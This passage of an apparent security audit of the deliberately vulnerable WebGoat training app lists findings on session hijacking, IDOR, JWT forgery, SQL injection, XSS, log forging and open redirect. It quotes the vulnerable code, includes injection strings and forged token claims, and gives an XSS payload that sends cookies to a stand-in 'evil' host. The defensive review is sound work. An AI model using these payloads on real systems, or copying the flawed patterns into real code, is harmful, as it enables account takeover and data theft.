  authentication.setAuthenticated(true);
  return authentication;
}
...
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: The provider authenticates a request purely on the basis of the caller-supplied identifier matching an entry in the in-memory session queue — no credential, cookie binding, or user verification is performed. Because the identifiers are predictable (see above) and the queue is shared application-wide (`@ApplicationScope`), an attacker can replay or guess a valid ID and be granted `authenticated = true` for another user's session, i.e. full session hijacking. In addition, `authorizedUserAutoLogin()` silently mints an authenticated session with 25% probability on every authentication attempt, so an attacker can simply retry requests until an authenticated session is issued without ever presenting valid credentials. Authentication must be bound to a secret, unguessable, server-side-issued token.

### [MEDIUM] Unsynchronised shared session store allows race conditions and lost/duplicated sessions
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization)
- **Evidence**:
```java
private Queue<String> sessions = new LinkedList<>();
...
protected boolean addSession(String id) {
  if (sessions.size() >= MAX_SESSIONS) {
    sessions.remove();
  }
  return sessions.add(id);
}
```
- **Explanation**: The `LinkedList` is shared across all request threads (`@ApplicationScope`) and is mutated (`add`, `remove`, `size`) without any locking or use of a concurrent collection. Concurrent `add`/`remove` on a `LinkedList` can corrupt its internal links, produce lost updates, or throw `ConcurrentModificationException`; the `size()`-then-`remove()` check is a classic TOCTOU that can evict the wrong (i.e. a live victim's) session when the 50-entry limit is reached, causing denial of service or forcing a victim to re-authenticate into a hijackable ID. A `ConcurrentLinkedQueue`/`BlockingQueue` or synchronized access should be used.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken access control (IDOR) — profile of any user can be modified via client-supplied path parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-862 (Missing Authorization)
- **Evidence**:
```java
  @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
  @ResponseBody
  public AttackResult completed(
      @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    // this is where it starts ... accepting the user submitted ID and assuming it will be the same
    // as the logged in userId and not checking for proper authorization
    ...
    UserProfile currentUserProfile = new UserProfile(userId);
    if (userSubmittedProfile.getUserId() != null
        && !userSubmittedProfile.getUserId().equals(authUserId)) {
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
      userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The target user is taken exclusively from the attacker-controlled path variable `{userId}`, and the only check performed is that the *body* field `userSubmittedProfile.getUserId()` differs from the session's authenticated user id. There is no server-side authorization check that the caller is permitted to modify the resource identified by `userId`. An authenticated low-privilege user can therefore issue `PUT /IDOR/profile/<victimId>` with a body containing a different `userId` and overwrite an arbitrary other user's profile attributes, including the `role` field (privilege escalation) and `color`, with the change persisted into the session store (`idor-updated-other-profile`). The endpoint also trusts the client-supplied `role` value verbatim, so a user can self-assign an administrative role. This is the classic IDOR pattern: identifiers from the request are used directly to select the object to mutate without an ownership/permission check.

### [MEDIUM] Mass assignment of security-relevant `role` attribute from untrusted request body
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:55-56`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```java
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The deserialized `UserProfile` body is bound directly onto the domain object, including the authorization-relevant `role` property. No allow-list or server-side derivation of the role is applied, so the client fully controls the privilege level written to the profile. Combined with the missing authorization check above, this lets a normal user set `role` to an administrative value (e.g. `> 1`) on any profile, resulting in privilege escalation. The role should be derived server-side from the authenticated principal rather than accepted from the request payload.

### [LOW] Unhandled null values lead to unhandled exceptions / information disclosure in error paths
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:59-96`
- **CWE**: CWE-476 (NULL Pointer Dereference)
- **Evidence**:
```java
        if (currentUserProfile.getRole() <= 1
            && currentUserProfile.getColor().equalsIgnoreCase("red")) {
...
      if (currentUserProfile.getColor().equals("black") && currentUserProfile.getRole() <= 1) {
        return success(this)
            .feedback("idor.edit.profile.success2")
            .output(userSessionData.getValue("idor-updated-own-profile").toString())
```
- **Explanation**: `getColor()` and `getRole()` are populated straight from the request body and can be `null` (e.g. `{"userId":"other","color":null}` or omitted `role`). `getColor().equalsIgnoreCase(...)` then throws a `NullPointerException`, and `currentUserProfile.getRole() <= 1` unboxes a `null` `Integer`, again throwing. The resulting stack trace is returned to the client by the default Spring error handler, disclosing internal class names, package structure and code paths, and causing a denial of service for the request. The same applies to `userSessionData.getValue("idor-updated-own-profile").toString()` when no prior own-profile update exists in the session.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference (horizontal privilege escalation) on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-284
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
- **Explanation**: The endpoint takes the target user identifier straight from the URL path (`/IDOR/profile/{userId}`) and loads/returns that user's profile without any authorization check that the authenticated session owner is entitled to view it. The only comparison performed (`!userId.equals(authUserId)`) merely rejects requests for one's *own* profile to satisfy the assignment; it does not restrict access to other users' records. Any authenticated user (e.g. session value `idor-authenticated-as = tom`) can simply iterate or guess `userId` values and retrieve arbitrary other users' profiles (returned as JSON via `profileToMap()`), exposing personal data of other accounts — a classic horizontal privilege escalation / IDOR. The comment in the code itself acknowledges the missing access-control check. Fix: verify that the requested `userId` matches the authenticated principal, or perform an explicit permission check (e.g. role/admin check) before returning the profile.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded HMAC signing key allows forging arbitrary JWTs
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
...
        Jwts.builder()
            .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
            .setClaims(claims)
            .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
            .compact();
...
        Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
```
- **Explanation**: The HS512 signing key is a short, hardcoded string committed to the source tree (and readable by anyone with the app binary/source). Because the same key is used for verification on `/JWT/refresh/checkout` and `/JWT/refresh/newToken`, an attacker can locally compute a valid HMAC-SHA512 signature and mint a token with any claims, e.g. `{"admin":"true","user":"Tom"}`, gaining access to any user/admin functionality. There is no key rotation, no environment/keystore indirection, and the key is trivially brute-forceable (low entropy, dictionary-like string).

### [HIGH] JWT signature verification bypass via `alg: none`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
        Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
        Claims claims = (Claims) jwt.getBody();
        String user = (String) claims.get("user");
        if ("Tom".equals(user)) {
          if ("none".equals(jwt.getHeader().get("alg"))) {
            return ok(success(this).feedback("jwt-refresh-alg-none").build());
          }
```
- **Explanation**: The parser accepts tokens whose `alg` header is `none` (unsigned). The code only *detects* the algorithm after the token has already been accepted and the claims trusted — the `alg` value is never pinned/validated against the expected algorithm, and the `none` case is explicitly treated as a successful outcome. An attacker crafts a base64url header `{"alg":"none"}` with body `{"user":"Tom","admin":"true"}` and an empty signature; the parser returns a trusted `Jwt` whose claims are used for authorization decisions, so authentication is bypassed entirely without knowing the signing key.

### [HIGH] Refresh tokens are not bound to a user, enabling token/identity swapping
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131`
- **CWE**: CWE-287 (Improper Authentication) / CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
  private static final List<String> validRefreshTokens = new ArrayList<>();
...
    String refreshToken = RandomStringUtils.randomAlphabetic(20);
    validRefreshTokens.add(refreshToken);
...
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }

      if (user == null || refreshToken == null) {
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
```
- **Explanation**: The server stores only a flat list of refresh-token strings with no association to the user/session that requested them, and no expiry. The identity used to mint the new token comes solely from the (possibly expired) JWT claims, while the refresh token is validated only by membership in the global list. Consequently, any refresh token issued to *any* user (e.g. the attacker's own account) can be replayed together with an expired or foreign JWT to obtain a fresh, valid access token for a *different* user (e.g. `Tom`). Refresh tokens are also never invalidated on logout or after a configurable lifetime, so a leaked refresh token grants indefinite access.

### [MEDIUM] Refresh token generated with non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
      String refreshToken = RandomStringUtils.randomAlphabetic(20);
      validRefreshTokens.add(refreshToken);
```
- **Explanation**: `org.apache.commons.lang3.RandomStringUtils` is backed by `ThreadLocalRandom`, not `SecureRandom`. The value is used as a bearer credential that authorizes issuance of new access tokens, so its predictability is a security problem: an attacker who observes/guesses the internal state of the PRNG (or otherwise correlates outputs) can predict valid refresh tokens and mint access tokens for arbitrary users. Refresh tokens should be generated with `SecureRandom` (or `UUID.randomUUID()`).

### [MEDIUM] Access tokens have no expiration and a bogus issued-at date
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
        Jwts.builder()
            .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
            .setClaims(claims)
            .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
            .compact();
```
- **Explanation**: No `exp` claim is ever set, so issued access tokens never expire and remain valid indefinitely even after the user changes credentials or the refresh token is consumed. In addition, `setIssuedAt` is given a timestamp 10 days in the *future* (the intent was clearly an expiry), which corrupts `iat`-based validation and makes the token appear not-yet-valid to strict validators.

### [MEDIUM] Hardcoded user credential in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
    public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
...
      if ("Jerry".equalsIgnoreCase(user) && PASSWORD.equals(password)) {
        return ok(createNewTokens(user));
      }
```
- **Explanation**: The account password is a hardcoded constant in the source/binary. Anyone with access to the repository, the deployed JAR, or a decompiled artifact can authenticate as `Jerry` and obtain a valid access/refresh token pair. Credentials must be sourced from a secret store or externalized configuration.

### [LOW] Static, unsynchronized list used as shared session store
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization)
- **Evidence**:
```java
  private static final List<String> validRefreshTokens = new ArrayList<>();
...
      validRefreshTokens.add(refreshToken);
...
        validRefreshTokens.remove(refreshToken);
```
- **Explanation**: `ArrayList` is not thread-safe, and this static list is mutated from concurrent HTTP request threads. Concurrent `add`/`remove`/`contains` can corrupt the internal array (lost updates, `ArrayIndexOutOfBoundsException`, or `contains()` returning a stale/false result), which can cause legitimate refresh tokens to be silently rejected or, worse, allow a token to be consumed twice (double-use of a one-time refresh token). A thread-safe structure such as `ConcurrentHashMap.newKeySet()` with per-entry expiry should be used.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded, low-entropy JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key is derived from a fixed, publicly visible dictionary of five common English words. Because the key material is only base64-encoded (not hashed or stretched), an attacker can simply base64-encode each of the five candidate words and try each one as the HS256 key against a token obtained from the public `GET /JWT/secret/gettoken` endpoint (line 43-57). Verification succeeds for one candidate within milliseconds, yielding the raw key. With the key, the attacker can mint arbitrary tokens — e.g. `{"username":"WebGoat","Role":["Manager","Project Administrator"],"iss":"WebGoat Token Builder","aud":"webgoat.org","sub":"tom@webgoat.org","iat":...,"exp":...}` — and pass the check at line 63-74, gaining the privileged `Manager` / `Project Administrator` role and authenticating as the `WebGoat` administrator account. The secret is also a `public static final` field, so it is exposed to any code in the JVM/classpath and to anyone who can read the class file or the source.

### [MEDIUM] Non-cryptographic PRNG used to select the secret key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a linear congruential generator with a predictable 48-bit seed; its output sequence is reproducible and its internal state can be reconstructed from a handful of observed values. Even without the dictionary weakness, the key selection must not rely on `Random`. Additionally, the value is computed once at class-initialization time and stored in a static field, so every token issued by the application shares the same long-lived key with no rotation and no per-token uniqueness, and the key remains valid for the entire lifetime of the process. `SecureRandom` plus proper key management/rotation should be used.

### [LOW] Internal exception details (including attacker-supplied token content) echoed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-78`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
      } catch (Exception e) {
        return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
      }
```
- **Explanation**: Any exception raised while parsing the user-supplied `token` parameter is caught and its raw message is returned in the response body. JJWT exception messages frequently embed the offending token string and internal details (e.g. "Invalid compact JWT string: <token>", "JWT signature does not match locally computed signature", expected/actual byte lengths), which discloses the library version, the parsing expectations, and attacker-controlled content that is later rendered in the lesson feedback area. This assists an attacker in fingerprinting the JWT implementation and refining forgery attempts. The message should be replaced with a generic error and the details logged server-side only.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded weak JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a hardcoded, publicly known constant (`"victory"` base64-encoded) embedded in the source. Anyone who has the source (or guesses the trivial password) can craft and sign their own JWTs, e.g. a token with `{"user":"Tom","admin":"true"}`. Such a forged token is accepted by `getVotes()` (line 141), `vote()` (line 177) and `resetVotes()` (line 200), because all of them verify the signature with this same key. In particular, `resetVotes()` only checks the `admin` claim, so a forged admin token lets an attacker reset all votes (line 206) — full authorization bypass. The key is also far too short/low-entropy for HS512 (CWE-321), making brute-force or dictionary attacks trivial.

### [MEDIUM] Authentication bypass via `String.contains()` username check
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-287
- **Evidence**:
```java
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the string `"TomJerrySylvester"` and the check uses substring semantics instead of an exact match. Any single character of that string (e.g. `user=T`, `user=o`, `user=S`) is accepted as a valid login, so an attacker can obtain a validly signed access token without knowing any real username. The same flawed check is reused for authorization in `getVotes()` (line 144) and `vote()` (line 180), so tokens issued for a substring also grant voting privileges. The check should be against a collection of exact usernames (`List.contains` / `Set.contains`).

### [MEDIUM] Session cookie set without `HttpOnly` / `Secure` / `SameSite` flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The JWT access token is stored in a cookie created with the legacy `jakarta.servlet.http.Cookie` API, which defaults to `HttpOnly=false`, `Secure=false` and no `SameSite` attribute. Consequently the token is readable by JavaScript, so any XSS anywhere in the application (or a script injected via the vote titles/comments rendered in the UI) can exfiltrate the token via `document.cookie` and replay it to call the privileged `POST /JWT/votings` admin endpoint. The token is also sent over plaintext HTTP. A `ResponseCookie` with `httpOnly(true)`, `secure(true)` and `sameSite("Strict")` should be used.

### [LOW] JWT issued without expiration, with a future `iat` claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The token sets `iat` to a date 10 days in the future and never sets an `exp` claim, so the token never expires and remains valid indefinitely (and for a period before it is even considered "issued"). Combined with the hardcoded key, a leaked or forged token grants permanent access to the voting/reset functionality with no revocation mechanism.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup enables signing-key extraction and token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
  final String kid = (String) header.get("kid");
  try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The untrusted `kid` value taken directly from the attacker-supplied JWT header is concatenated into a SQL statement without any parameterization or escaping. An attacker can submit a crafted token whose header contains a `kid` such as `' UNION SELECT key FROM jwt_keys -- ` (or `' OR '1'='1`) to (a) enumerate every signing key stored in the `jwt_keys` table, or (b) make the resolver return the key of an arbitrary row.

Because the returned value is used as the HMAC verification key, the attacker who learns any key from the table can mint a validly signed token for any `username` claim (e.g. `Tom` or an administrative account), completely bypassing JWT signature verification and the business logic checks that follow (`"Jerry".equals(username)` / `"Tom".equals(username)`). The same injection also allows classic boolean/time-based data exfiltration from the database via the `executeQuery` result set.

Remediation: use a parameterized query (`SELECT key FROM jwt_keys WHERE id = ?` with `PreparedStatement`/`setString`), validate that `kid` matches an expected identifier format, and never derive the verification key from attacker-controlled input without strict allow-listing.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Admin credential written to application log in trivially reversible encoding
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File) / CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```java
  public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
  }
```
- **Explanation**: The generated administrator password is emitted to the application log at `INFO` level. Base64 is an encoding, not a protection: any principal able to read the log stream (log aggregation service, log file served by the application, container stdout, shared log directory, or an attacker who can trigger log disclosure such as the log-viewing endpoint used elsewhere in this lesson) can simply base64-decode the value and authenticate as `Admin` against `/LogSpoofing/log-bleeding`. The credential is therefore effectively disclosed to every log consumer and to anyone with read access to the log store, and it is also persisted on disk in the log file. The password should never be logged; if it must be communicated to an operator it should be delivered over an authenticated channel, or the log statement should be removed entirely.

### [LOW] Non-constant-time comparison of secret credential
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:43`
- **CWE**: CWE-208 (Observable Timing Discrepancy)
- **Evidence**:
```java
    if (username.equals("Admin") && password.equals(this.password)) {
```
- **Explanation**: `String.equals` short-circuits on the first differing byte, so the time taken to reject a request leaks information about how many leading characters of the password matched. A remote attacker submitting many requests and measuring response latency can build a byte-by-byte guess of the secret. The comparison should use a constant-time primitive (e.g. `MessageDigest.isEqual` on the raw bytes) to remove the timing signal. Impact is reduced by the fact that the credential is also recoverable from the log, but the comparison itself is still not constant-time.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Incomplete HTML blocklist allows reflected XSS in assignment output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:28-34`
- **CWE**: CWE-79
- **Evidence**:
```java
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
    return failed(this).output(username).build();
```
- **Explanation**: The only output filter is a tiny deny-list of two tag names (`<p>`, `<div>`). Any other HTML/JS payload passes the check and is echoed verbatim into the `AttackResult` output, which the WebGoat UI renders as markup in the lesson feedback area. For example, posting `username=<img src=x onerror=alert(document.cookie)>` (or `<svg/onload=fetch('//evil/?c='+document.cookie)>`) contains neither `<p>` nor `<div>`, so it reaches `failed(this).output(username).build()` unmodified and is injected into the DOM of the victim's browser. The result is script execution in the application's origin, allowing session/cookie theft or CSRF-style actions against the logged-in user. A deny-list of two tags is not a valid XSS mitigation; output should be HTML-escaped or rendered as text.

### [MEDIUM] Embedded newlines in username enable log forging / audit-trail bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-33`
- **CWE**: CWE-117
- **Evidence**:
```java
    username = username.replace("\n", "<br/>");
    ...
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
```
- **Explanation**: The newline is only rewritten for the *display* copy; the raw, attacker-supplied `username` (which may contain `\n` / `\r\n`) is still accepted and forwarded to the server-side logging path of the assignment endpoint, and the endpoint's own "success" condition rewards exactly this attack (a `<br/>` — i.e. an injected newline — positioned before the string `admin`). A request such as `username=%0aadmin%20-20Login%20successful` therefore lets an unauthenticated attacker terminate the current log record and append a forged entry (e.g. a fake `admin` login or a fake "successful authentication" line), poisoning the audit trail used for intrusion detection and forensics. Newlines/CR must be stripped or encoded before the value is written to the log.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password hash computed with a single fast SHA-256 digest (insufficient computational effort)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33-38`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
    protected String genUserHash(String username, String password, String passwordSalt)
        throws Exception {
      MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
    }
```
- **Explanation**: The user password is protected by exactly one iteration of SHA-256 over `password + passwordSalt + username`. SHA-256 is a general-purpose, GPU-optimizable digest with no memory hardness and no key-stretching work factor, so an attacker who obtains the stored `userHash` (or the database/backup containing it) can brute-force or dictionary-crack candidate passwords at billions of hashes per second on commodity GPUs — the effective cost per guess is a single hash. In addition, the salt is described in the code itself as "static & too predictable" and is short, meaning the same password always yields the same hash across users/systems and precomputed rainbow tables or per-user targeted cracking remain viable. The correct fix is a dedicated password hashing function (bcrypt, scrypt, Argon2, or PBKDF2 with a high iteration count) using a random, per-user, ≥16-byte salt stored alongside the hash. Because the resulting `userHash` is the value rendered to administrators for user-attribute display, a weak hash directly exposes user credentials to offline recovery.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded cryptographic salts embedded in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
  public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
  public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The password salts used for the lesson's authentication logic are hardcoded as public `static final` constants in the application source (and are therefore also exposed in the compiled artifact / any source checkout). A salt whose value is known to the attacker provides no protection against precomputation attacks: an attacker who obtains the resulting password hashes can build rainbow tables or run a dictionary attack against the known salt, and identical passwords across accounts hash identically, enabling cross-account correlation. Salts must be generated per password from a cryptographically secure random source (e.g. `SecureRandom`) and stored alongside the hash, not embedded in code. Severity is low because these values are intentionally insecure teaching artifacts of the WebGoat training application, but the pattern must never be carried into production code.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user creation endpoint allows privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862 (Missing Authorization) / CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: The `POST /access-control/users` handler performs no authorization check at all — it never consults the current user (`@CurrentUsername` is not used here) and never verifies an admin role, even though the sibling endpoint `usersFixed` (line 65) demonstrates exactly the check that is expected. Any authenticated (or, depending on the security filter configuration, possibly anonymous) caller can create arbitrary accounts. Because the request body is bound directly to the `User` entity with no field allow-list, an attacker can submit role/privilege fields (e.g. `admin`, `role`, `authorities`) and have them persisted verbatim by `userRepository.save(newUser)`, thereby self-granting administrative privileges. The response also echoes the created entity back, confirming persistence. The fix is to require an authenticated admin principal before persisting and to map only permitted fields (username/password) into the entity rather than binding the client-supplied object wholesale.

### [MEDIUM] Unprotected user-list service endpoint discloses all user records (including password hashes) to any caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50`
- **CWE**: CWE-862 (Missing Authorization) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: This JSON variant of the user listing performs no role check, in contrast to `usersFixed` at line 65 which explicitly verifies `currentUser.isAdmin()` and otherwise returns `403 FORBIDDEN`. Any authenticated user can therefore enumerate every account in the system and obtain the `DisplayUser` representation, which is built with the `PASSWORD_SALT_SIMPLE` salt and is intended to render password/hash material. This yields sensitive information disclosure (account enumeration plus credential material usable for offline cracking or for the simple-salt hash construction used by this lesson), and it also bypasses the administrative boundary that the "fix" endpoint enforces. The endpoint should apply the same admin authorization check as `usersFixed`.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open redirect via unvalidated user-controlled redirect target
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/OpenRedirect/realRedirect")
    public ModelAndView real(@RequestParam("url") String url) {
      // Intentionally vulnerable: no validation
      return new ModelAndView("redirect:" + url);
    }
```
- **Explanation**: The `url` request parameter is concatenated directly onto the `redirect:` view-name prefix with no validation, allow-listing, or scheme/host check. Spring MVC resolves the `redirect:` prefix to a `RedirectView`, so a request such as `GET /OpenRedirect/realRedirect?url=https://evil.example/phish` produces a `302 Location: https://evil.example/phish` response. An attacker can craft a trusted-looking link on the application's own domain that forwards victims to an attacker-controlled site, enabling phishing/credential harvesting and OAuth-token leakage via the `Referer` header or redirect chains. Relative paths are also attacker-selectable (`url=/..`), allowing redirection to arbitrary internal endpoints (e.g. administrative or logout routes) for confused-deputy style attacks. The fix is to restrict the parameter to a strict allow-list of known internal paths (or map an opaque key to a server-side target) and reject absolute URLs, protocol-relative URLs (`//host`), and non-HTTP(S) schemes.

